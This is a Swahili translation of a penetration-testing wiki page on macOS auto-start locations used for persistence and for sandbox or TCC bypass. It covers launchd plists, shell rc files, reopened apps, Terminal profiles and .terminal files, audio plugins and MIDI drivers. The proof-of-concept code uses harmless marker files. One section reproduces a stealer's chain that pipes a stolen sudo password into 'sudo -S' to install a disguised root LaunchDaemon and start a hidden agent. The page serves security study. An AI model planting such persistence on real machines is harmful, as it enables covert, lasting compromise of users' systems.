# <span class="translation-source-anchor" id="macos-auto-start"></span>Kuanzisha Kiotomatiki kwa macOS

{{#include ../banners/hacktricks-training.md}}

Sehemu hii inategemea kwa kiasi kikubwa mfululizo wa blogu [**Beyond the good ol' LaunchAgents**](https://theevilbit.github.io/beyond/). Lengo lake ni kubainisha maeneo ambayo kuandika faili kunaweza kusababisha utekelezaji wa msimbo baadaye, tukio linalochochea utekelezaji huo, na ruhusa zinazohitajika. Kuwepo kwa eneo hakuthibitishi kuwa utaratibu huo umewezeshwa. Ukaguzi wa ndani ulioelezwa hapa chini ulifanywa kwenye macOS 26.5.2 (5 Oktoba 2026); hauonyeshi tabia ya kila toleo la macOS.

> [!NOTE]
> “Kuchochewa na uandishi” hakumaanishi kila mara “huanza mara tu baada ya kuandika.” Baadhi ya maeneo husomwa tu wakati wa kuingia, programu mahususi inapoanzishwa, au mtumiaji anapotekeleza kitendo fulani. Uwezo wa kuandika mzigo ndani ya kazi ambayo tayari imesanidiwa pia ni tofauti na ruhusa ya kusajili kazi mpya. Jaribu katika akaunti ya muda au VM kabla ya kutegemea mbinu fulani.

## <span class="translation-source-anchor" id="sandbox-bypass"></span>Kukwepa Sanduku la Mchanga

> [!TIP]
> Hapa unaweza kupata maeneo ya kuanzisha yanayofaa kwa **kukwepa sanduku la mchanga** na kukuwezesha kutekeleza kitu kwa urahisi kwa **kukiiandika kwenye faili** na **kusubiri** kitendo cha **kawaida sana** cha **mtumiaji**, **muda maalum** au **kitendo unachoweza kutekeleza kwa kawaida** ukiwa ndani ya sanduku la mchanga bila kuhitaji ruhusa za root.

### Launchd

- Muhimu kwa kukwepa sanduku la mchanga: [✅](https://emojipedia.org/check-mark-button)
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations"></span>Maeneo

- **`/Library/LaunchAgents`**
  - **Kichochezi**: Kuingia kwa mtumiaji (au usajili wa wazi)
  - Inahitaji root
- **`/Library/LaunchDaemons`**
  - **Kichochezi**: Kuwasha mfumo (au usajili wa wazi)
  - Inahitaji root
- **`/System/Library/LaunchAgents`**
  - **Kichochezi**: Kuingia kwa mtumiaji; eneo la mfumo la Apple lililolindwa
- **`/System/Library/LaunchDaemons`**
  - **Kichochezi**: Kuwasha mfumo; eneo la mfumo la Apple lililolindwa
- **`~/Library/LaunchAgents`**
  - **Kichochezi**: Kuingia tena

Hakuna eneo la `~/Library/LaunchDaemons` linalochunguzwa na `launchd`. Kazi za kila mtumiaji huwekwa kwenye `~/Library/LaunchAgents`; saraka ya daemoni za mfumo ni `/Library/LaunchDaemons`. [Mwongozo wa Apple wa kuanzisha launchd](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html) unaeleza maeneo yanayochunguzwa.

> [!TIP]
> Jambo la kuvutia ni kwamba, **`launchd`** ina orodha ya sifa iliyopachikwa katika sehemu ya Mach-O `__Text.__config`, ambayo ina huduma nyingine zinazojulikana na ambazo launchd lazima ianzishe. Zaidi ya hayo, huduma hizi zinaweza kuwa na `RequireSuccess`, `RequireRun` na `RebootOnSuccess`, zinazomaanisha kwamba lazima ziendeshwe na zikamilike kwa mafanikio.
>
> Bila shaka, haiwezi kurekebishwa kwa sababu ya sahihi ya msimbo.

#### <span class="translation-source-anchor" id="description--exploitation"></span>Maelezo na Unyonyaji

**`launchd`** ndiyo **mchakato** wa **kwanza** unaotekelezwa na kianzi cha mfumo wa uendeshaji wa OX wakati wa kuwasha, na wa mwisho kukamilika wakati wa kuzima. Inapaswa kuwa na **PID 1** kila wakati. Mchakato huu **husoma na kutekeleza** usanidi uliobainishwa katika **plist** za **ASEP** katika:

- `/Library/LaunchAgents`: Ajenti za kila mtumiaji zilizosakinishwa na msimamizi
- `/Library/LaunchDaemons`: Daemon za mfumo mzima zilizosakinishwa na msimamizi
- `/System/Library/LaunchAgents`: Ajenti za kila mtumiaji zinazotolewa na Apple.
- `/System/Library/LaunchDaemons`: Daemon za mfumo mzima zinazotolewa na Apple.

Mtumiaji anapoingia, `launchd` hupakia plist zilizo katika `~/Library/LaunchAgents` ya mtumiaji huyo kwa ruhusa za mtumiaji huyo. Kazi huanzishwa kulingana na funguo zake; kupakia plist pekee hakumaanishi kwamba mchakato utaanza mara moja.

**Tofauti kuu kati ya ajenti na daemon ni kwamba ajenti hupakiwa mtumiaji anapoingia, na daemon hupakiwa mfumo unapowashwa** (kwa kuwa kuna huduma kama ssh zinazohitaji kutekelezwa kabla ya mtumiaji yeyote kufikia mfumo). Pia, ajenti zinaweza kutumia GUI, ilhali daemon zinahitaji kuendeshwa chinichini.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
        <string>com.apple.someidentifier</string>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>touch /tmp/launched</string>
    </array>
    <key>RunAtLoad</key><true/> <!--Execute at system startup-->
    <key>StartInterval</key>
    <integer>800</integer> <!--Execute each 800s-->
    <key>KeepAlive</key>
    <dict>
        <key>SuccessfulExit</key><false/> <!--Re-execute if exit unsuccessful-->
        <!--If previous is true, then re-execute in successful exit-->
    </dict>
</dict>
</plist>
```

Kila kipengele cha `ProgramArguments` ni hoja tofauti; `launchd` haichanganui mfuatano mmoja kama amri ya shell. Mfano uliosahihishwa hapo juu unaweza kukaguliwa kisintaksia bila kuupakia kwa kutumia `plutil -lint /path/to/example.plist`. Tazama ingizo la `man launchd.plist` katika mfumo wa ndani kwa maelezo kuhusu `ProgramArguments`, `RunAtLoad` na `KeepAlive`.

#### <span class="translation-source-anchor" id="file-event-triggers-in-existing-jobs"></span>Vichochezi vya matukio ya faili katika kazi zilizopo

Ajenti au daemon **ambayo tayari imepakiwa** inaweza kutumia `WatchPaths` kuanza njia iliyotajwa inapobadilika. `QueueDirectories` huanzisha kazi wakati saraka ina faili; `StartOnMount` huanzisha kazi sauti inapowekwa. [Mwongozo wa Apple kuhusu launchd](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html#//apple_ref/doc/uid/10000172i-CH2-SW9) una mifano ya `WatchPaths` na `QueueDirectories`. Kuandika kwenye faili inayofuatiliwa huchochea **kazi ambayo tayari imesanidiwa**; huwezesha utekelezaji wa msimbo wowote tu ikiwa mwandishi anaweza pia kudhibiti programu inayotekelezwa na kazi hiyo, hati, au data ambayo kazi hiyo huchakata. Kuandika tu plist mpya nje ya eneo linalochanganuliwa au kusajiliwa hakuipakii.

PoC hii inayojisafisha husajili **ajenti ya muda ya mtumiaji** yenye jina la kipekee, hubadilisha faili yake inayofuatiliwa pekee, kisha huondoa ajenti hiyo. Iliendeshwa kwa mafanikio kwenye macOS 26.5.2 bila kuondoka kwenye akaunti au kuwasha upya:

```python
import os, pathlib, plistlib, subprocess, tempfile, time, uuid

label = f"org.hacktricks.watchtest.{uuid.uuid4().hex}"
target = f"gui/{os.getuid()}"
with tempfile.TemporaryDirectory(prefix="ht-watch-") as root:
    base = pathlib.Path(root)
    watched, marker, plist = base / "watched", base / "ran", base / "agent.plist"
    watched.write_text("before\n")
    plist.write_bytes(plistlib.dumps({
        "Label": label,
        "ProgramArguments": ["/usr/bin/touch", str(marker)],
        "WatchPaths": [str(watched)],
        "RunAtLoad": False,
    }))
    subprocess.run(["launchctl", "bootstrap", target, str(plist)], check=True)
    try:
        marker.unlink(missing_ok=True)
        watched.write_text("after\n")
        for _ in range(30):
            if marker.exists():
                break
            time.sleep(0.1)
        print("watch fired:", marker.exists())
    finally:
        subprocess.run(["launchctl", "bootout", f"{target}/{label}"], check=True)
```

Uendeshaji wa ndani ulionyesha `watch fired: True`, na `bootout` ilifanikiwa. `launchctl bootstrap` inatumika hapa ndani ya PoC iliyotengwa pekee; **haihitajiki** kwa kazi ambayo tayari imepakiwa. Ili kutathmini kazi iliyopo kwa usalama, soma plist yake na njia halisi ya `ProgramArguments`, kisha angalia kama faili inayotekelezeka au faili inayotafsiriwa inayohusika inaweza kuandikika bila kuibadilisha.

Kuna hali ambapo **ajenti inahitaji kutekelezwa kabla mtumiaji hajaingia**; hizi huitwa **PreLoginAgents**. Kwa mfano, hii ni muhimu katika kutoa teknolojia saidizi wakati wa kuingia. Pia zinapatikana katika `/Library/LaunchAgents` (tazama [**hapa**](https://github.com/HelmutJ/CocoaSampleCode/tree/master/PreLoginAgents) mfano).

> [!TIP]
> Faili mpya za usanidi wa Daemon au Agent **zitapakiwa baada ya kuwasha upya au kwa kutumia** `launchctl load <target.plist>` Pia **inawezekana kupakia faili za .plist bila kiendelezi hicho** kwa kutumia `launchctl -F <file>` (hata hivyo, faili hizo za plist hazitapakiwa kiotomatiki baada ya kuwasha upya).\
> Pia inawezekana **kusitisha** kwa kutumia `launchctl unload <target.plist>` (mchakato unaorejelewa nao utasitishwa),
>
> Ili **kuhakikisha** kwamba hakuna **chochote** (kama vile ubatilishaji) **kinachozuia** **Agent** au **Daemon** **ku** **fanya kazi**, endesha: `sudo launchctl load -w /System/Library/LaunchDaemons/com.apple.smdb.plist`

Orodhesha mawakala na daemon wote waliopakiwa na mtumiaji wa sasa:

```bash
launchctl list
```

#### <span class="translation-source-anchor" id="example-malicious-launchdaemon-chain-password-reuse"></span>Mfano wa mnyororo hasidi wa LaunchDaemon (kutumia tena nenosiri)

Mwizi wa taarifa wa hivi majuzi wa macOS alitumia tena **nenosiri la sudo lililonaswa** ili kusakinisha wakala wa mtumiaji na LaunchDaemon ya root:<sup>[[1]](#references)</sup>

- Andika mzunguko wa wakala kwenye `~/.agent` na uufanye utekelezeke.
- Tengeneza plist katika `/tmp/starter` inayoelekeza kwa wakala huyo.
- Tumia tena nenosiri lililoibwa kwa `sudo -S` ili kuinakili hadi `/Library/LaunchDaemons/com.finder.helper.plist`, kuweka `root:wheel`, na kuipakia kwa `launchctl load`.
- Anzisha wakala kimyakimya kupitia `nohup ~/.agent >/dev/null 2>&1 &` ili kutenganisha matokeo.

```bash
printf '%s\n' "$pw" | sudo -S cp /tmp/starter /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S chown root:wheel /Library/LaunchDaemons/com.finder.helper.plist
printf '%s\n' "$pw" | sudo -S launchctl load /Library/LaunchDaemons/com.finder.helper.plist
nohup "$HOME/.agent" >/dev/null 2>&1 &
```
> [!WARNING]
> Kuweka plist ya daemon katika `/Library/LaunchDaemons` hakuifanyi kuwa salama kwa kuipa umiliki wa mtumiaji. `launchd` huhitaji umiliki na ruhusa zinazofaa kwa kazi za mfumo na inaweza kukataa plist isiyo salama. Daemon inayomilikiwa na root kwa kawaida huendeshwa kama root isipokuwa usanidi wake uchague akaunti nyingine. Kagua `UserName`, `GroupName`, umiliki na uchunguzi wa `launchctl` wa kazi hiyo; usihitimishe utambulisho wa mtumiaji anayeendesha programu kutokana na jina la mmiliki wa plist pekee.

#### <span class="translation-source-anchor" id="more-info-about-launchd"></span>Maelezo zaidi kuhusu launchd

**`launchd`** ni mchakato wa **kwanza** katika hali ya mtumiaji unaoanzishwa na **kernel**. Mchakato lazima uanze **kwa mafanikio** na **hauwezi kutoka au kuharibika**. Hata **unalindwa** dhidi ya baadhi ya **ishara za kuukatisha**.

Mojawapo ya mambo ya kwanza ambayo `launchd` hufanya ni **kuanzisha** **daemon** zote kama vile:

- **Daemon za kipima muda** zinazotegemea muda wa kutekelezwa:
  - `com.apple.atrun.plist` huita `/usr/libexec/atrun` kwa `StartInterval = 30` sekunde katika macOS 26.5.2; hali yake halisi ya kuwezeshwa inaweza kutofautiana na kitufe cha `Disabled` cha plist kwa sababu launchd huhifadhi ubatilishaji kando.
  - `com.vix.cron.plist` huita `/usr/sbin/cron` wakati `/usr/lib/cron/tabs` ina kazi. `com.apple.systemstats.daily` ni huduma tofauti iliyoratibiwa, si daemon ya cron.
- **Daemoni za mtandao** kama vile:
  - `org.cups.cups-lpd`: Husikiliza kupitia TCP (`SockType: stream`) kwa kutumia `SockServiceName: printer`
    - SockServiceName lazima iwe mlango au huduma kutoka `/etc/services`
  - `com.apple.xscertd.plist`: Husikiliza kwenye TCP kupitia mlango wa 1640
- **Daemoni za njia** zinazoendeshwa njia iliyobainishwa inapobadilika:
  - `com.apple.postfix.master`: Hukagua njia `/etc/postfix/aliases`
- **Daemoni za arifa za IOKit**:
  - `com.apple.xartstorageremoted`: `"com.apple.iokit.matching" => { "com.apple.device-attach" => { "IOMatchLaunchStream" => 1 ...`
- **Mlango wa Mach:**
  - `com.apple.xscertd-helper.plist`: Inaonyesha jina `com.apple.xscertd.helper` katika kipengee cha `MachServices`
- **Wakala wa Matukio ya Mtumiaji:**
  - Hii ni tofauti na ya awali. Husababisha launchd kuanzisha programu kulingana na tukio mahususi. Hata hivyo, katika hali hii, programu kuu inayohusika si `launchd` bali ni `/usr/libexec/UserEventAgent`. Hupakia programu-jalizi kutoka kwenye folda iliyozuiwa na SIP /System/Library/UserEventPlugins/, ambapo kila programu-jalizi hubainisha kianzilishi chake katika ufunguo wa `XPCEventModuleInitializer` au, kwa programu-jalizi za zamani, katika kamusi ya `CFPluginFactories`, chini ya ufunguo wa `FB86416D-6164-2070-726F-70735C216EC0` wa `Info.plist` yake.

### <span class="translation-source-anchor" id="shell-startup-files"></span>faili za uanzishaji wa shell

Maelezo: [https://theevilbit.github.io/beyond/beyond_0001/](https://theevilbit.github.io/beyond/beyond_0001/)<sup>[[2]](#references)</sup>\
Maelezo (xterm): [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

- Yanafaa kupita sandbox: [✅](https://emojipedia.org/check-mark-button)
- Kupita TCC: [✅](https://emojipedia.org/check-mark-button)
  - Lakini unahitaji kupata programu inayoweza kupita TCC na inayotekeleza shell inayopakia faili hizi

#### <span class="translation-source-anchor" id="locations-1"></span>Mahali

- **`~/.zshenv`** (au faili mpya zaidi iliyokusanywa ya **`~/.zshenv.zwc`**)
  - **Kichochezi**: Uendeshaji wowote wa kawaida wa zsh, ikijumuisha `zsh -c` isiyo ya mwingiliano; `zsh -f` huruka faili za uanzishaji za mtumiaji.
- **`~/.zshrc`**
  - **Kichochezi**: zsh ya mwingiliano huanza.
- **`~/.zprofile`, `~/.zlogin`**
  - **Kichochezi**: Zsh ya kuingia inapoanza; faili hizi husomwa kabla na baada ya `.zshrc`, mtawalia.
- **`/etc/zshenv`, `/etc/zprofile`, `/etc/zshrc`, `/etc/zlogin`**
  - **Kichochezi**: Fungua terminali yenye zsh
  - Huhitaji ruhusa za root
- **`~/.zlogout`**
  - **Kichochezi**: Zsh ya kuingia inapotoka kawaida; si kila terminali au ganda linapotoka.
- **`/etc/zlogout`**
  - **Kichochezi**: Funga terminali yenye zsh
  - Huhitaji ruhusa za root
- Huenda kuna maelezo zaidi katika: **`man zsh`**
- **`~/.bashrc`**
  - **Kichochezi**: Anzisha Bash ya **kawaida, isiyo ya kuingia** . Bash ya kuingia shirikishi huisoma tu ikiwa faili ya kuingia imeiingiza waziwazi.
- **`~/.bash_profile`, `~/.bash_login`, `~/.profile`**
  - **Kichochezi**: Anzisha Bash ya kuingia; faili ya kwanza inayoweza kusomwa katika mpangilio huo huendeshwa. `~/.profile` hurukwa ikiwa mojawapo ya faili mbili za awali ipo.
- **`/etc/profile`**
  - **Kichochezi**: Anzisha Bash ya kuingia; kuibadilisha kunahitaji ruhusa za root.
- **`~/.tcshrc`** au, ikiwa haipo, **`~/.cshrc`**
  - **Kichochezi**: Anzisha `tcsh`, ikijumuisha `tcsh -c` isiyo shirikishi kwenye Mac hii. Mtumiaji lazima aendeshe `tcsh` mwenyewe; si ganda chaguomsingi la macOS.
- **`~/.login`**
  - **Kichochezi**: Anzisha `tcsh` ya kuingia baada ya faili yake ya rc.
- `~/.xinitrc`, `~/.xserverrc`, `/opt/X11/etc/X11/xinit/xinitrc.d/`
  - **Kichochezi**: Ilitarajiwa kuwashwa na xterm, lakini **haijasakinishwa** na hata baada ya kusakinishwa hitilafu hii hutokea: xterm: `DISPLAY is not set`<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="description--exploitation-1"></span>Maelezo na Unyonyaji

Unapoanzisha mazingira ya ganda kama vile `zsh` au `bash`, **baadhi ya faili za uanzishaji huendeshwa**. Kwa sasa macOS hutumia `/bin/zsh` kama ganda chaguomsingi. Iwapo Terminali au SSH huanzisha ganda la kuingia au shirikishi hutegemea usanidi wake; usidhani kuwa kila faili iliyoorodheshwa hapo juu huendeshwa katika kila kipindi. Ingawa `bash` na `sh` pia zipo kwenye macOS, lazima ziitishwe waziwazi ili zitumike.<sup>[[2]](#references)</sup> [Marejeo ya faili za uanzishaji za zsh](https://zsh.sourceforge.io/Doc/Release/Files.html) yanaeleza mpangilio, ubatilishaji wa `ZDOTDIR`, na kanuni ya `.zwc`.

Jaribio lifuatalo la kusoma pekee lilitumia `ZDOTDIR` ya muda kwenye macOS 26.5.2. Linaonyesha ni faili zipi za mtumiaji zilisomwa; hakuna faili halisi ya uanzishaji wa ganda iliyobadilishwa:

```bash
lab=$(mktemp -d)
for name in zshenv zprofile zshrc zlogin zlogout; do
  printf 'print -r -- %s >> "$ZDOTDIR/seen"\n' "$name" > "$lab/.$name"
done
for flags in -c -ic -lc -lic; do
  : > "$lab/seen"
  ZDOTDIR="$lab" /bin/zsh "$flags" ':'
  printf '%s: %s\n' "$flags" "$(tr '\n' ' ' < "$lab/seen")"
done
rm -r "$lab"
```

Mpangilio ulioonekana ulikuwa `-c`: `zshenv`; `-ic`: `zshenv zshrc`; `-lc`: `zshenv zprofile zlogin`; `-lic`: `zshenv zprofile zshrc zlogin zlogout`. `ZDOTDIR` lazima iwe tayari imeelekezwa kwenye saraka mbadala; kuandika tu faili kwenye saraka yoyote hakutoshi.

[Marejeo ya uanzishaji wa Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html) hutofautisha maganda ya kuingia na yale shirikishi. Kwenye mashine ya majaribio ya macOS 26.5.2, `HOME` ya pekee iliyokuwa na faili zote nne za uanzishaji za mtumiaji ilitoa matokeo haya: `bash -c` → hakuna, `bash -ic` → `.bashrc`, `bash -lc` na `bash -lic` → `.bash_profile` pekee. Kuondoa `.bash_profile` kulifanya Bash ya kuingia isome `.bash_login`, kisha `.profile` ilipoondolewa pia. `BASH_ENV` inaweza kuelekeza Bash isiyo shirikishi kwenye faili, lakini kigezo hicho cha mazingira lazima kiwe tayari kimewekwa katika mchakato unaoiita. Amri ya wazi ya `exit` kutoka Bash ya kuingia inaweza pia kupakia `~/.bash_logout`.

Mwongozo wa ndani wa `tcsh(1)` unaeleza mpangilio wake tofauti wa uanzishaji. Ukitumia `HOME` ya muda, `/bin/tcsh -c :` ilisoma `.tcshrc`, au `.cshrc` ikiwa `.tcshrc` haikuwepo. Kipindi cha kuingia cha `tcsh` cha muda kilisoma `.tcshrc` na `.login`. Ukaguzi huu uliunda na kuondoa faili za muda pekee.

### <span class="translation-source-anchor" id="re-opened-applications"></span>Programu zilizofunguliwa tena

> [!CAUTION]
> Kusanidi matumizi mabaya yaliyoonyeshwa na kutoka kisha kuingia tena, au hata kuwasha upya, hakukusababisha programu kutekelezwa katika majaribio. Huenda programu inahitaji kuwa inaendeshwa wakati hatua hizi zinafanywa.

**Maelezo ya kiufundi**: [https://theevilbit.github.io/beyond/beyond_0021/](https://theevilbit.github.io/beyond/beyond_0021/)<sup>[[4]](#references)</sup>

- Inasaidia kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location"></span>Mahali

- **`~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`**
  - **Kichochezi**: Anzisha upya programu zilizofunguliwa tena

#### <span class="translation-source-anchor" id="description--exploitation-2"></span>Maelezo na Matumizi Mabaya

Programu zote zitakazofunguliwa tena zimo ndani ya plist `~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist`<sup>[[4]](#references)</sup>

Kwa hiyo, ili kufanya programu zitakazofunguliwa tena zianzishe yako mwenyewe, unahitaji tu **kuongeza programu yako kwenye orodha**.

UUID inaweza kupatikana kwa kuorodhesha saraka hiyo au kwa kutumia `ioreg -rd1 -c IOPlatformExpertDevice | awk -F'"' '/IOPlatformUUID/{print $4}'`

Ili kuangalia programu zitakazofunguliwa tena, unaweza kufanya hivi:

```bash
defaults -currentHost read com.apple.loginwindow TALAppsToRelaunchAtLogin
#or
plutil -p ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

Ili **kuongeza programu kwenye orodha hii** , unaweza kutumia:

```bash
# Adding iTerm2
/usr/libexec/PlistBuddy -c "Add :TALAppsToRelaunchAtLogin: dict" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BackgroundState 2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:BundleID com.googlecode.iterm2" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Hide 0" \
    -c "Set :TALAppsToRelaunchAtLogin:$:Path /Applications/iTerm.app" \
    ~/Library/Preferences/ByHost/com.apple.loginwindow.<UUID>.plist
```

### <span class="translation-source-anchor" id="terminal-preferences"></span>Mapendeleo ya Kituo cha Amri

Maelezo ya kiufundi: [https://theevilbit.github.io/beyond/beyond_0020/](https://theevilbit.github.io/beyond/beyond_0020/)<sup>[[5]](#references)</sup>

- Inasaidia kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
- Kukwepa TCC: [✅](https://emojipedia.org/check-mark-button)
  - Terminal hutumia ruhusa za FDA za mtumiaji anayeitumia

#### <span class="translation-source-anchor" id="location-1"></span>Mahali

- **`~/Library/Preferences/com.apple.Terminal.plist`**
  - **Kichochezi**: Fungua dirisha au kichupo kipya cha Terminal ukitumia wasifu ambao mipangilio yake ya Shell ina amri ya uanzishaji

#### <span class="translation-source-anchor" id="description--exploitation-3"></span>Maelezo na Matumizi Mabaya

Katika **`~/Library/Preferences`** huhifadhiwa mapendeleo ya mtumiaji katika programu. Baadhi ya mapendeleo haya yanaweza kuwa na usanidi wa **kutekeleza programu/skripti nyingine**.<sup>[[5]](#references)</sup>

Kwa mfano, Terminal inaweza kutekeleza amri wakati wa kuanzisha:

<figure><img src="../images/image (1148).png" alt="" width="495"><figcaption></figcaption></figure>

Usanidi huu huakisiwa kwenye faili ya **`~/Library/Preferences/com.apple.Terminal.plist`** kama ifuatavyo:

```bash
[...]
"Window Settings" => {
    "Basic" => {
      "CommandString" => "touch /tmp/terminal_pwn"
      "Font" => {length = 267, bytes = 0x62706c69 73743030 d4010203 04050607 ... 00000000 000000cf }
      "FontAntialias" => 1
      "FontWidthSpacing" => 1.004032258064516
      "name" => "Basic"
      "ProfileCurrentVersion" => 2.07
      "RunCommandAsShell" => 0
      "type" => "Window Settings"
    }
[...]
```

Ikiwa wasifu husika una amri ya kuanzisha na Terminal inasoma mapendeleo hayo, kipindi kipya kinachotumia wasifu huo kinaweza kuitekeleza. [Mwongozo wa sasa wa Terminal wa Apple](https://support.apple.com/guide/terminal/trmlshll/mac) unaeleza amri ya **Shell → Startup** kwa kila wasifu. Kufungua Terminal tu bila kuanzisha kipindi kipya kinachotumia wasifu huo hakutoshi. Mabadiliko ya mapendeleo yaliyo hapa chini **hayak** utekelezwa kwenye Mac ya utafiti.

Unaweza kuongeza hili kupitia CLI kwa kutumia:

```bash
# Add
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" 'touch /tmp/terminal-start-command'" $HOME/Library/Preferences/com.apple.Terminal.plist
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"RunCommandAsShell\" 0" $HOME/Library/Preferences/com.apple.Terminal.plist

# Remove
/usr/libexec/PlistBuddy -c "Set :\"Window Settings\":\"Basic\":\"CommandString\" ''" $HOME/Library/Preferences/com.apple.Terminal.plist
```

### <span class="translation-source-anchor" id="terminal-scripts--other-file-extensions"></span>Skripti za Terminal / viendelezi vingine vya faili

- Husaidia kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
- Kukwepa TCC: [✅](https://emojipedia.org/check-mark-button)
  - Terminal kutumia ruhusa za FDA za mtumiaji anayeitumia

#### <span class="translation-source-anchor" id="location-2"></span>Mahali

- **Popote**
  - **Kichochezi**: Fungua faili husika ya `.terminal`, `.command`, au `.tool`

#### <span class="translation-source-anchor" id="description--exploitation-4"></span>Maelezo na Unyonyaji

Mtumiaji akifungua faili ya mipangilio ya **`.terminal`** , Terminal inaweza kuunda kipindi kutoka kwenye wasifu wake; faili zinazotekelezeka za **`.command`** na **`.tool`** pia zinaweza kufunguka katika Terminal. Hiki ni kichochezi cha wazi cha kufungua faili, si utekelezaji unaotokana na kufungua Terminal tu. Ufikiaji wowote wa TCC uliorithiwa hutegemea ruhusa halisi za Terminal na operesheni inayojaribiwa. Mfano wa kihistoria ulio hapa chini haukuendeshwa kwenye Mac ya utafiti.

Ijaribu kwa kutumia:

```bash
# Prepare the payload
cat > /tmp/test.terminal << EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>CommandString</key>
	<string>/usr/bin/touch /tmp/ht-terminal-file-marker</string>
	<key>ProfileCurrentVersion</key>
	<real>2.0600000000000001</real>
	<key>RunCommandAsShell</key>
	<false/>
	<key>name</key>
	<string>exploit</string>
	<key>type</key>
	<string>Window Settings</string>
</dict>
</plist>
EOF

# Trigger it
open /tmp/test.terminal

# After inspecting the marker, remove the disposable file and marker:
rm -f /tmp/test.terminal /tmp/ht-terminal-file-marker
```

Unaweza pia kutumia viendelezi vya **`.command`**, **`.tool`**, vyenye maudhui ya kawaida ya skripti za shell; navyo vitafunguliwa na Terminal.

> [!CAUTION]
> Ikiwa Terminal ina **Ufikiaji Kamili wa Diski** , itaweza kukamilisha kitendo hicho (kumbuka kuwa amri itakayotekelezwa itaonekana kwenye dirisha la Terminal).

### <span class="translation-source-anchor" id="audio-plugins"></span>Programu-jalizi za Sauti

Maelezo: [https://theevilbit.github.io/beyond/beyond_0013/](https://theevilbit.github.io/beyond/beyond_0013/)<sup>[[6]](#references)</sup>\
Maelezo: [https://posts.specterops.io/audio-unit-plug-ins-896d3434a882](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)<sup>[[7]](#references)</sup>

- Husaidia kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
- Kukwepa TCC: [🟠](https://emojipedia.org/large-orange-circle)
  - Unaweza kupata ufikiaji wa ziada wa TCC

#### <span class="translation-source-anchor" id="location-3"></span>Mahali

- **`/Library/Audio/Plug-Ins/HAL`**
  - Huhitaji haki za root
  - **Kichochezi**: Seva ya Core Audio inapakia programu-jalizi ya kifaa cha HAL inayooana; kuwasha upya seva kunaweza kuifanya itambue tena kifaa
- **`/Library/Audio/Plug-ins/Components`**
  - Huhitaji haki za root
  - **Kichochezi**: Programu mwenyeji wa sauti hutambua na kuanzisha Audio Unit iliyosakinishwa
- **`~/Library/Audio/Plug-ins/Components`**
  - **Kichochezi**: Programu mwenyeji wa sauti hutambua na kuanzisha Audio Unit iliyosakinishwa
- **`/System/Library/Components`**
  - Mahali yaliyotolewa na Apple na kulindwa na mfumo
  - **Kichochezi**: Programu mwenyeji wa sauti huanzisha kipengele cha mfumo kinacholingana

#### <span class="translation-source-anchor" id="description"></span>Maelezo

Kulingana na maelezo ya awali, inawezekana **kukompaili baadhi ya programu-jalizi za sauti** na kuzifanya zipakiwe.<sup>[[6]](#references)[[7]](#references)</sup>

Programu-jalizi za vifaa vya HAL na Audio Units hutumia njia tofauti za upakiaji. [Mwongozo wa Apple wa upangishaji wa Audio Unit](https://developer.apple.com/library/archive/documentation/MusicAudio/Conceptual/CoreAudioOverview/ARoadmaptoCommonTasks/ARoadmaptoCommonTasks.html) unasema kwamba programu mwenyeji lazima itafute na kuanzisha kipengele; kunakili kipengele kwenye saraka ya kutafuta au kuwasha upya `coreaudiod` hakuthibitishi peke yake kwamba kimetekelezwa. Programu-jalizi za AUv2 huendeshwa ndani ya mchakato wa programu mwenyeji, ilhali [mwongozo wa sasa wa Apple kuhusu Audio Unit](https://developer.apple.com/documentation/audiotoolbox/incorporating-audio-effects-and-instruments) unasema kuwa kwa chaguomsingi AUv3 huendeshwa katika mchakato tofauti kwenye macOS. Masharti ya sahihi, sandbox na uthibitishaji wa maktaba hutegemea programu mwenyeji. Hakuna programu-jalizi ya sauti iliyosakinishwa au kutekelezwa kwenye Mac ya utafiti.

### <span class="translation-source-anchor" id="coremidi-drivers-midiserver"></span>Viendeshi vya CoreMIDI (MIDIServer)

Maelezo: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- Husaidia kukwepa sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Msimbo wako huendeshwa ndani ya mchakato wa `MIDIServer`, si ndani ya sandbox ya programu yako
- Kukwepa TCC: [🔴](https://emojipedia.org/large-red-circle)
  - `MIDIServer` huendeshwa chini ya wasifu wake wa sandbox ya `seatbelt`

#### <span class="translation-source-anchor" id="location-4"></span>Mahali

- **`~/Library/Audio/MIDI Drivers/*.plugin`**
  - Hakuna ruhusa za root zinazohitajika (mtumiaji anaweza kuandika)
